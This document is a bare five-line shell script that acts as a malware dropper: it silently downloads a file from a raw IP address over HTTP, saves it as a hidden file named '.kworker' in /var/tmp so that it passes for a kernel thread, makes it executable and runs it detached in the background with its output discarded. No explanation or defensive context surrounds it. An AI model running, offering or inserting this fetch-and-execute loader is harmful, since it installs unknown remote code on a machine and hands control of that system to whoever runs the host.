#!/bin/sh
u="http://45.61.169.12/x"
wget -q "$u" -O /var/tmp/.kworker
chmod 700 /var/tmp/.kworker
nohup /var/tmp/.kworker >/dev/null 2>&1 &
